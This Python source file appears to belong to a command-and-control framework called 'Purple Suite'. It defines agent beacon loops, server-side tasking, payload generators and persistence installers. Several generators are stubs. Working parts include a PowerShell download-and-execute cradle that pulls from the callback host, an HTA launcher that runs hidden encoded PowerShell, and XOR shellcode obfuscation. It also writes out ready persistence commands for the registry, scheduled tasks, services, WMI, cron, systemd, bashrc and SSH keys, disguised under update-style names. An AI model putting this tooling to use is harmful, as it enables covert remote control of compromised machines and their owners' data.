#!/usr/bin/env python3
"""
Purple Suite Agent Tasking System
==================================
Binds agents to task execution with full C2 integration.

Features:
- Callback URL management
- Heartbeat/beacon logic
- Task pull → execution → result push
- Binary payload generation
- Loader stubs
- Persistence mechanisms
- Evasion techniques integration
"""

import base64
import hashlib
import hmac
import json
import logging
import os
import secrets
import struct
import threading
import time
import uuid
from abc import ABC, abstractmethod
from dataclasses import dataclass, field
from datetime import datetime, timedelta
from enum import Enum, auto
from typing import Dict, List, Optional, Any, Callable, Tuple, Union
from queue import Queue
import zlib

from .types import (
    Agent, AgentInfo, Task, TaskResult, TaskStatus, TaskType,
    Platform, CommProtocol
)
from .protocol import (
    MessageType, C2Message, MessageCodec, EncryptionEngine,
    create_beacon_message, parse_beacon_message,
    create_task_message, parse_task_message,
    create_result_message, parse_result_message,
    HTTPProfile, HTTP_PROFILES
)
from .state import get_state_store, get_event_bus, EventType, Event

logger = logging.getLogger(__name__)


class CallbackType(Enum):
    """Types of C2 callbacks."""
    HTTP = "http"
    HTTPS = "https"
    DNS = "dns"
    SMB = "smb"
    TCP = "tcp"
    ICMP = "icmp"
    WEBSOCKET = "websocket"


class EvasionTechnique(Enum):
    """Available evasion techniques."""
    # Process
    PROCESS_HOLLOWING = "process_hollowing"
    PROCESS_DOPPELGANGING = "process_doppelganging"
    PROCESS_HERPADERPING = "process_herpaderping"

    # Injection
    DLL_INJECTION = "dll_injection"
    SHELLCODE_INJECTION = "shellcode_injection"
    APC_INJECTION = "apc_injection"
    THREAD_HIJACKING = "thread_hijacking"
    EARLY_BIRD = "early_bird"

    # Memory
    DIRECT_SYSCALL = "direct_syscall"
    INDIRECT_SYSCALL = "indirect_syscall"
    HEAP_ENCRYPTION = "heap_encryption"
    STACK_SPOOFING = "stack_spoofing"

    # Network
    DOMAIN_FRONTING = "domain_fronting"
    JA3_RANDOMIZATION = "ja3_random"
    DNS_OVER_HTTPS = "doh"
    MALLEABLE_C2 = "malleable"

    # Anti-Analysis
    ANTI_DEBUG = "anti_debug"
    ANTI_VM = "anti_vm"
    ANTI_SANDBOX = "anti_sandbox"
    SLEEP_OBFUSCATION = "sleep_obfuscation"


class PersistenceMethod(Enum):
    """Persistence methods."""
    # Windows
    REGISTRY_RUN = "reg_run"
    REGISTRY_RUNONCE = "reg_runonce"
    SCHEDULED_TASK = "schtask"
    SERVICE = "service"
    WMI_SUBSCRIPTION = "wmi"
    STARTUP_FOLDER = "startup"
    DLL_SEARCH_ORDER = "dll_search"
    COM_HIJACK = "com_hijack"
    BITS_JOB = "bits"
    PRINT_MONITOR = "print_monitor"

    # Linux
    CRON_JOB = "cron"
    SYSTEMD_SERVICE = "systemd"
    RC_LOCAL = "rc_local"
    BASHRC = "bashrc"
    SSH_AUTH_KEYS = "ssh_keys"
    LD_PRELOAD = "ld_preload"

    # Cross-platform
    GOLDEN_TICKET = "golden_ticket"


@dataclass
class CallbackConfig:
    """Configuration for a callback channel."""
    callback_id: str
    callback_type: CallbackType
    host: str
    port: int

    # HTTP specifics
    uri: str = "/api/v1"
    user_agent: str = "Mozilla/5.0"
    http_profile: str = "default"
    headers: Dict[str, str] = field(default_factory=dict)

    # Timing
    beacon_interval: int = 60  # seconds
    jitter_percent: int = 20

    # Security
    encryption_key: bytes = field(default_factory=lambda: secrets.token_bytes(32))
    use_ssl: bool = True
    ssl_verify: bool = False

    # Proxy
    proxy_host: Optional[str] = None
    proxy_port: Optional[int] = None
    proxy_type: str = "http"  # http, socks4, socks5

    # Rotation
    rotation_interval: int = 0  # 0 = no rotation
    fallback_callbacks: List[str] = field(default_factory=list)

    # Domain fronting
    domain_front_host: Optional[str] = None


@dataclass
class AgentConfig:
    """Complete agent configuration."""
    agent_id: str
    callbacks: List[CallbackConfig] = field(default_factory=list)

    # Identification
    platform: Platform = Platform.WINDOWS
    arch: str = "x64"

    # Behavior
    beacon_interval: int = 60
    jitter_percent: int = 20
    kill_date: Optional[datetime] = None
    working_hours: Optional[Tuple[int, int]] = None  # (start_hour, end_hour)

    # Evasion
    evasion_techniques: List[EvasionTechnique] = field(default_factory=list)
    sleep_technique: str = "default"  # default, syscall, apc, thread

    # Persistence
    persistence_methods: List[PersistenceMethod] = field(default_factory=list)
    auto_persist: bool = False

    # Execution
    spawn_process: str = ""  # Process to spawn into
    ppid_spoof: bool = False
    block_dlls: bool = True  # Block non-Microsoft DLLs

    # Anti-analysis
    anti_debug: bool = True
    anti_vm: bool = False
    anti_sandbox: bool = True
    sandbox_evasion_time: int = 0  # Seconds to delay execution


@dataclass
class AgentTask:
    """A task for an agent to execute."""
    task_id: str
    agent_id: str
    task_type: TaskType
    command: str
    args: Dict[str, Any] = field(default_factory=dict)

    # Execution
    timeout: int = 300  # seconds
    run_in_memory: bool = True
    output_format: str = "text"  # text, json, binary

    # Status
    status: TaskStatus = TaskStatus.PENDING
    created_at: datetime = field(default_factory=datetime.now)
    sent_at: Optional[datetime] = None
    completed_at: Optional[datetime] = None

    # Results
    success: bool = False
    output: str = ""
    error: Optional[str] = None


@dataclass
class LoaderConfig:
    """Configuration for agent loader/stager."""
    loader_type: str  # shellcode, dll, exe, ps1, vbs, hta, etc.
    payload_type: str  # staged, stageless

    # Execution
    execution_method: EvasionTechnique = EvasionTechnique.SHELLCODE_INJECTION
    spawn_to: str = ""  # Process to inject into

    # Encoding
    encoding: str = "xor"  # xor, aes, rc4, base64
    encoding_key: bytes = field(default_factory=lambda: secrets.token_bytes(16))
    iterations: int = 1

    # Obfuscation
    obfuscate: bool = True
    string_obfuscation: bool = True
    control_flow_obfuscation: bool = False

    # Anti-analysis
    anti_analysis: bool = True
    sandbox_checks: List[str] = field(default_factory=list)


# === Task Types ===

class TaskHandler(ABC):
    """Base class for task handlers."""

    @abstractmethod
    def execute(self, task: AgentTask) -> TaskResult:
        """Execute the task and return result."""
        pass


class ShellTaskHandler(TaskHandler):
    """Handler for shell command tasks."""

    def execute(self, task: AgentTask) -> TaskResult:
        """Execute shell command."""
        # This would be implemented in the actual agent
        # Here we define the interface
        result = TaskResult(
            task_id=task.task_id,
            agent_id=task.agent_id,
            status=TaskStatus.COMPLETED,
            output="",
            completed_at=datetime.now()
        )
        return result


class AssemblyTaskHandler(TaskHandler):
    """Handler for .NET assembly execution."""

    def execute(self, task: AgentTask) -> TaskResult:
        """Execute .NET assembly in memory."""
        result = TaskResult(
            task_id=task.task_id,
            agent_id=task.agent_id,
            status=TaskStatus.COMPLETED,
            output="",
            completed_at=datetime.now()
        )
        return result


class PowerShellTaskHandler(TaskHandler):
    """Handler for PowerShell tasks."""

    def execute(self, task: AgentTask) -> TaskResult:
        """Execute PowerShell command/script."""
        result = TaskResult(
            task_id=task.task_id,
            agent_id=task.agent_id,
            status=TaskStatus.COMPLETED,
            output="",
            completed_at=datetime.now()
        )
        return result


# === Agent Runtime ===

class AgentRuntime:
    """
    Agent runtime that handles beacon logic and task execution.
    This is the core logic that would run on a compromised host.
    """

    def __init__(self, config: AgentConfig):
        self.config = config
        self.agent_id = config.agent_id
        self.codec = MessageCodec(config.callbacks[0].encryption_key if config.callbacks else secrets.token_bytes(32))

        # State
        self._running = False
        self._current_callback_idx = 0
        self._task_queue: Queue = Queue()
        self._pending_results: List[TaskResult] = []

        # Handlers
        self._task_handlers: Dict[TaskType, TaskHandler] = {
            TaskType.SHELL: ShellTaskHandler(),
            TaskType.EXECUTE_ASSEMBLY: AssemblyTaskHandler(),
            TaskType.POWERSHELL: PowerShellTaskHandler(),
        }

        # Callbacks
        self._on_task_received: List[Callable[[AgentTask], None]] = []
        self._on_task_complete: List[Callable[[TaskResult], None]] = []

    def start(self):
        """Start the agent runtime."""
        if self._running:
            return

        self._running = True

        # Start beacon thread
        threading.Thread(target=self._beacon_loop, daemon=True).start()

        # Start task processor
        threading.Thread(target=self._task_loop, daemon=True).start()

        logger.info(f"Agent {self.agent_id} started")

    def stop(self):
        """Stop the agent runtime."""
        self._running = False
        logger.info(f"Agent {self.agent_id} stopped")

    def _beacon_loop(self):
        """Main beacon loop."""
        while self._running:
            try:
                # Check kill date
                if self.config.kill_date and datetime.now() > self.config.kill_date:
                    logger.info("Kill date reached, stopping agent")
                    self._running = False
                    break

                # Check working hours
                if self.config.working_hours:
                    hour = datetime.now().hour
                    start, end = self.config.working_hours
                    if not (start <= hour < end):
                        time.sleep(60)
                        continue

                # Perform beacon
                self._beacon()

                # Calculate sleep time with jitter
                base_sleep = self.config.beacon_interval
                jitter = base_sleep * (self.config.jitter_percent / 100)
                sleep_time = base_sleep + (secrets.randbelow(int(jitter * 2)) - jitter)
                time.sleep(max(1, sleep_time))

            except Exception as e:
                logger.error(f"Beacon error: {e}")
                time.sleep(30)

    def _beacon(self):
        """Perform a single beacon."""
        callback = self._get_current_callback()
        if not callback:
            return

        try:
            # Build beacon message
            info = AgentInfo(
                agent_id=self.agent_id,
                hostname=os.environ.get("COMPUTERNAME", "unknown"),
                username=os.environ.get("USERNAME", "unknown"),
                os=self.config.platform.value,
                arch=self.config.arch,
                pid=os.getpid(),
                integrity="medium"
            )

            beacon = create_beacon_message(info)

            # Add pending results
            if self._pending_results:
                beacon.payload["results"] = [
                    {
                        "task_id": r.task_id,
                        "status": r.status.value,
                        "output": r.output,
                        "error": r.error
                    }
                    for r in self._pending_results
                ]
                self._pending_results.clear()

            # Encode and send
            data = self.codec.encode(beacon)
            response_data = self._send_beacon(callback, data)

            if response_data:
                # Decode response
                response = self.codec.decode(response_data)
                self._process_response(response)

        except Exception as e:
            logger.error(f"Beacon failed: {e}")
            self._rotate_callback()

    def _get_current_callback(self) -> Optional[CallbackConfig]:
        """Get the current callback configuration."""
        if not self.config.callbacks:
            return None
        return self.config.callbacks[self._current_callback_idx % len(self.config.callbacks)]

    def _rotate_callback(self):
        """Rotate to the next callback."""
        if len(self.config.callbacks) > 1:
            self._current_callback_idx = (self._current_callback_idx + 1) % len(self.config.callbacks)
            logger.info(f"Rotated to callback {self._current_callback_idx}")

    def _send_beacon(self, callback: CallbackConfig, data: bytes) -> Optional[bytes]:
        """Send beacon data and receive response."""
        # This would implement actual network communication
        # For now, return None (no tasks)
        logger.debug(f"Would send {len(data)} bytes to {callback.host}:{callback.port}")
        return None

    def _process_response(self, response: C2Message):
        """Process C2 response containing tasks."""
        if response.type == MessageType.TASK:
            task_data = parse_task_message(response)
            task = AgentTask(
                task_id=task_data.get("task_id", str(uuid.uuid4())[:8]),
                agent_id=self.agent_id,
                task_type=TaskType(task_data.get("type", "shell")),
                command=task_data.get("command", ""),
                args=task_data.get("args", {})
            )
            self._task_queue.put(task)

            for callback in self._on_task_received:
                try:
                    callback(task)
                except Exception:
                    pass

    def _task_loop(self):
        """Task execution loop."""
        while self._running:
            try:
                task = self._task_queue.get(timeout=1.0)
                self._execute_task(task)
            except Exception:
                continue

    def _execute_task(self, task: AgentTask):
        """Execute a single task."""
        task.status = TaskStatus.RUNNING
        task.sent_at = datetime.now()

        handler = self._task_handlers.get(task.task_type)
        if not handler:
            result = TaskResult(
                task_id=task.task_id,
                agent_id=self.agent_id,
                status=TaskStatus.FAILED,
                error=f"Unknown task type: {task.task_type}",
                completed_at=datetime.now()
            )
        else:
            try:
                result = handler.execute(task)
            except Exception as e:
                result = TaskResult(
                    task_id=task.task_id,
                    agent_id=self.agent_id,
                    status=TaskStatus.FAILED,
                    error=str(e),
                    completed_at=datetime.now()
                )

        self._pending_results.append(result)

        for callback in self._on_task_complete:
            try:
                callback(result)
            except Exception:
                pass


# === C2 Server Side ===

class AgentTaskingManager:
    """
    Server-side manager for agent tasking.
    Handles task assignment, result collection, and agent management.
    """

    def __init__(self):
        self.state = get_state_store()
        self.event_bus = get_event_bus()

        # Agent tracking
        self.agents: Dict[str, Agent] = {}
        self.agent_configs: Dict[str, AgentConfig] = {}
        self.last_checkin: Dict[str, datetime] = {}

        # Task management
        self.pending_tasks: Dict[str, List[AgentTask]] = {}  # agent_id -> tasks
        self.task_results: Dict[str, TaskResult] = {}

        # Callbacks
        self._on_agent_checkin: List[Callable[[str, AgentInfo], None]] = []
        self._on_task_result: List[Callable[[TaskResult], None]] = []

        # Codec cache
        self._codecs: Dict[str, MessageCodec] = {}

    def register_agent(self, config: AgentConfig) -> str:
        """Register a new agent configuration."""
        self.agent_configs[config.agent_id] = config
        self.pending_tasks[config.agent_id] = []

        if config.callbacks:
            self._codecs[config.agent_id] = MessageCodec(config.callbacks[0].encryption_key)

        logger.info(f"Registered agent config: {config.agent_id}")
        return config.agent_id

    def handle_beacon(self, agent_id: str, data: bytes) -> bytes:
        """
        Handle incoming beacon from agent.
        Returns encoded response with tasks.
        """
        if agent_id not in self._codecs:
            logger.warning(f"Unknown agent: {agent_id}")
            return b""

        codec = self._codecs[agent_id]

        try:
            # Decode beacon
            message = codec.decode(data)
            info = parse_beacon_message(message)

            # Update agent state
            self._update_agent(agent_id, info)

            # Process any results in beacon
            if "results" in message.payload:
                for result_data in message.payload["results"]:
                    self._process_result(agent_id, result_data)

            # Get pending tasks
            tasks = self._get_pending_tasks(agent_id)

            # Build response
            if tasks:
                task = tasks[0]  # Send one task at a time
                response = create_task_message(task.task_id, task.task_type.value, task.command, task.args)
                return codec.encode(response)
            else:
                # Empty response (no tasks)
                response = C2Message(
                    version=1,
                    type=MessageType.BEACON,
                    agent_id=agent_id,
                    timestamp=datetime.now(),
                    payload={"status": "ok"}
                )
                return codec.encode(response)

        except Exception as e:
            logger.error(f"Failed to handle beacon: {e}")
            return b""

    def _update_agent(self, agent_id: str, info: Dict[str, Any]):
        """Update agent state from beacon."""
        self.last_checkin[agent_id] = datetime.now()

        if agent_id not in self.agents:
            agent = Agent(
                agent_id=agent_id,
                hostname=info.get("hostname", "unknown"),
                username=info.get("username", "unknown"),
                os=info.get("os", "unknown"),
                arch=info.get("arch", "x64"),
                pid=info.get("pid", 0),
                integrity=info.get("integrity", "medium"),
                first_seen=datetime.now(),
                last_seen=datetime.now()
            )
            self.agents[agent_id] = agent
            self.state.add_agent(agent)

            # Emit event
            self.event_bus.publish(Event(
                type=EventType.AGENT_REGISTERED,
                source="tasking",
                data={"agent_id": agent_id, "info": info}
            ))
        else:
            self.agents[agent_id].last_seen = datetime.now()

            # Emit checkin event
            self.event_bus.publish(Event(
                type=EventType.AGENT_CHECKIN,
                source="tasking",
                data={"agent_id": agent_id}
            ))

        # Callbacks
        for callback in self._on_agent_checkin:
            try:
                callback(agent_id, info)
            except Exception:
                pass

    def _process_result(self, agent_id: str, result_data: Dict[str, Any]):
        """Process task result from agent."""
        result = TaskResult(
            task_id=result_data.get("task_id", "unknown"),
            agent_id=agent_id,
            status=TaskStatus(result_data.get("status", "completed")),
            output=result_data.get("output", ""),
            error=result_data.get("error"),
            completed_at=datetime.now()
        )

        self.task_results[result.task_id] = result

        # Update state
        self.state.complete_task(result.task_id, result)

        # Emit event
        self.event_bus.publish(Event(
            type=EventType.TASK_COMPLETED,
            source="tasking",
            data={
                "task_id": result.task_id,
                "agent_id": agent_id,
                "success": result.status == TaskStatus.COMPLETED
            }
        ))

        # Callbacks
        for callback in self._on_task_result:
            try:
                callback(result)
            except Exception:
                pass

    def _get_pending_tasks(self, agent_id: str) -> List[AgentTask]:
        """Get pending tasks for an agent."""
        return self.pending_tasks.get(agent_id, [])

    # === Public API ===

    def task_agent(self, agent_id: str, task_type: TaskType,
                   command: str, args: Optional[Dict] = None) -> str:
        """
        Create and queue a task for an agent.
        Returns task_id.
        """
        task = AgentTask(
            task_id=str(uuid.uuid4())[:8],
            agent_id=agent_id,
            task_type=task_type,
            command=command,
            args=args or {}
        )

        if agent_id not in self.pending_tasks:
            self.pending_tasks[agent_id] = []

        self.pending_tasks[agent_id].append(task)

        # Store in state
        state_task = Task(
            task_id=task.task_id,
            agent_id=agent_id,
            task_type=task_type.value,
            command=command,
            args=args or {},
            status=TaskStatus.PENDING,
            created_at=datetime.now()
        )
        self.state.add_task(state_task)

        logger.info(f"Queued task {task.task_id} for agent {agent_id}")
        return task.task_id

    def get_agent_status(self, agent_id: str) -> Optional[Dict[str, Any]]:
        """Get current status of an agent."""
        if agent_id not in self.agents:
            return None

        agent = self.agents[agent_id]
        last_seen = self.last_checkin.get(agent_id)

        return {
            "agent_id": agent_id,
            "hostname": agent.hostname,
            "username": agent.username,
            "os": agent.os,
            "arch": agent.arch,
            "pid": agent.pid,
            "integrity": agent.integrity,
            "last_seen": last_seen.isoformat() if last_seen else None,
            "pending_tasks": len(self.pending_tasks.get(agent_id, []))
        }

    def get_task_result(self, task_id: str) -> Optional[TaskResult]:
        """Get result of a task."""
        return self.task_results.get(task_id)

    def list_agents(self, active_only: bool = True) -> List[str]:
        """List all agents."""
        if not active_only:
            return list(self.agents.keys())

        # Active = checked in within last 5 minutes
        cutoff = datetime.now() - timedelta(minutes=5)
        return [
            agent_id for agent_id, last_seen in self.last_checkin.items()
            if last_seen > cutoff
        ]

    def kill_agent(self, agent_id: str) -> bool:
        """Send kill command to agent."""
        return bool(self.task_agent(agent_id, TaskType.SHELL, "exit"))

    # === Callbacks ===

    def on_agent_checkin(self, callback: Callable[[str, Dict], None]):
        """Register callback for agent checkin."""
        self._on_agent_checkin.append(callback)

    def on_task_result(self, callback: Callable[[TaskResult], None]):
        """Register callback for task results."""
        self._on_task_result.append(callback)


# === Payload Generation ===

class PayloadGenerator:
    """
    Generates agent payloads with various formats and evasion techniques.
    """

    def __init__(self):
        self.state = get_state_store()

    def generate_config(self,
                       callbacks: List[CallbackConfig],
                       platform: Platform = Platform.WINDOWS,
                       evasion: Optional[List[EvasionTechnique]] = None,
                       persistence: Optional[List[PersistenceMethod]] = None) -> AgentConfig:
        """Generate an agent configuration."""
        config = AgentConfig(
            agent_id=str(uuid.uuid4())[:8],
            callbacks=callbacks,
            platform=platform,
            evasion_techniques=evasion or [],
            persistence_methods=persistence or []
        )
        return config

    def generate_shellcode(self, config: AgentConfig,
                          loader_config: Optional[LoaderConfig] = None) -> bytes:
        """
        Generate shellcode payload.
        Returns raw shellcode bytes.
        """
        # This would generate actual shellcode
        # For now, return placeholder
        shellcode = b"\x90" * 100  # NOP sled placeholder

        if loader_config and loader_config.obfuscate:
            shellcode = self._obfuscate_shellcode(shellcode, loader_config)

        return shellcode

    def generate_exe(self, config: AgentConfig,
                    loader_config: Optional[LoaderConfig] = None) -> bytes:
        """Generate PE executable payload."""
        # Would generate actual PE
        return b"MZ" + b"\x00" * 100

    def generate_dll(self, config: AgentConfig,
                    loader_config: Optional[LoaderConfig] = None) -> bytes:
        """Generate DLL payload."""
        return b"MZ" + b"\x00" * 100

    def generate_powershell(self, config: AgentConfig) -> str:
        """Generate PowerShell stager."""
        callback = config.callbacks[0] if config.callbacks else None
        if not callback:
            return ""

        # PowerShell download cradle template
        script = f'''
$c = New-Object Net.WebClient
$c.Headers.Add("User-Agent", "{callback.user_agent}")
$d = $c.DownloadData("https://{callback.host}:{callback.port}{callback.uri}")
$k = [System.Text.Encoding]::UTF8.GetBytes("{base64.b64encode(callback.encryption_key).decode()}")
# Decrypt and execute in memory
'''
        return script

    def generate_hta(self, config: AgentConfig) -> str:
        """Generate HTA payload."""
        ps = self.generate_powershell(config)
        encoded = base64.b64encode(ps.encode('utf-16-le')).decode()

        hta = f'''
<html>
<head>
<script language="VBScript">
Sub RunPS()
    Set objShell = CreateObject("WScript.Shell")
    objShell.Run "powershell -enc {encoded}", 0, False
End Sub
RunPS()
Self.Close()
</script>
</head>
</html>
'''
        return hta

    def _obfuscate_shellcode(self, shellcode: bytes, config: LoaderConfig) -> bytes:
        """Apply obfuscation to shellcode."""
        if config.encoding == "xor":
            key = config.encoding_key
            result = bytearray()
            for i, b in enumerate(shellcode):
                result.append(b ^ key[i % len(key)])
            return bytes(result)

        elif config.encoding == "base64":
            return base64.b64encode(shellcode)

        return shellcode

    def generate_loader_stub(self, shellcode: bytes,
                            technique: EvasionTechnique,
                            target_process: str = "") -> bytes:
        """
        Generate a loader stub that executes shellcode using specified technique.
        Returns executable bytes.
        """
        # This would generate actual loader code
        # Technique-specific stubs would be implemented here
        stub = b"LOADER_STUB_PLACEHOLDER"
        return stub + shellcode


# === Persistence Installation ===

class PersistenceInstaller:
    """Generates persistence installation commands/scripts."""

    @staticmethod
    def get_command(method: PersistenceMethod,
                   payload_path: str,
                   platform: Platform) -> str:
        """Get command to install persistence."""
        if platform == Platform.WINDOWS:
            return PersistenceInstaller._windows_persistence(method, payload_path)
        elif platform == Platform.LINUX:
            return PersistenceInstaller._linux_persistence(method, payload_path)
        return ""

    @staticmethod
    def _windows_persistence(method: PersistenceMethod, payload_path: str) -> str:
        """Generate Windows persistence command."""
        if method == PersistenceMethod.REGISTRY_RUN:
            return f'reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v "Update" /t REG_SZ /d "{payload_path}" /f'

        elif method == PersistenceMethod.SCHEDULED_TASK:
            return f'schtasks /create /tn "SystemUpdate" /tr "{payload_path}" /sc onlogon /ru SYSTEM /f'

        elif method == PersistenceMethod.SERVICE:
            return f'sc create "WindowsUpdate" binPath= "{payload_path}" start= auto'

        elif method == PersistenceMethod.STARTUP_FOLDER:
            return f'copy "{payload_path}" "%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\"'

        elif method == PersistenceMethod.WMI_SUBSCRIPTION:
            return f'''
$filter = Set-WmiInstance -Class __EventFilter -Arguments @{{
    Name = "UpdateFilter"
    EventNamespace = "root\\cimv2"
    QueryLanguage = "WQL"
    Query = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_LocalTime'"
}}
$consumer = Set-WmiInstance -Class CommandLineEventConsumer -Arguments @{{
    Name = "UpdateConsumer"
    CommandLineTemplate = "{payload_path}"
}}
Set-WmiInstance -Class __FilterToConsumerBinding -Arguments @{{
    Filter = $filter
    Consumer = $consumer
}}
'''
        return ""

    @staticmethod
    def _linux_persistence(method: PersistenceMethod, payload_path: str) -> str:
        """Generate Linux persistence command."""
        if method == PersistenceMethod.CRON_JOB:
            return f'(crontab -l 2>/dev/null; echo "@reboot {payload_path}") | crontab -'

        elif method == PersistenceMethod.SYSTEMD_SERVICE:
            return f'''
cat > /etc/systemd/system/update.service << EOF
[Unit]
Description=System Update Service

[Service]
ExecStart={payload_path}
Restart=always

[Install]
WantedBy=multi-user.target
EOF
systemctl enable update.service
'''

        elif method == PersistenceMethod.BASHRC:
            return f'echo "{payload_path} &" >> ~/.bashrc'

        elif method == PersistenceMethod.SSH_AUTH_KEYS:
            return f'echo "command=\\"{payload_path}\\" ssh-rsa AAAAB..." >> ~/.ssh/authorized_keys'

        return ""


# === Singleton Instances ===

_tasking_manager: Optional[AgentTaskingManager] = None
_payload_generator: Optional[PayloadGenerator] = None


def get_tasking_manager() -> AgentTaskingManager:
    """Get the global tasking manager."""
    global _tasking_manager
    if _tasking_manager is None:
        _tasking_manager = AgentTaskingManager()
    return _tasking_manager


def get_payload_generator() -> PayloadGenerator:
    """Get the global payload generator."""
    global _payload_generator
    if _payload_generator is None:
        _payload_generator = PayloadGenerator()
    return _payload_generator


def reset_tasking():
    """Reset tasking components."""
    global _tasking_manager, _payload_generator
    _tasking_manager = None
    _payload_generator = None
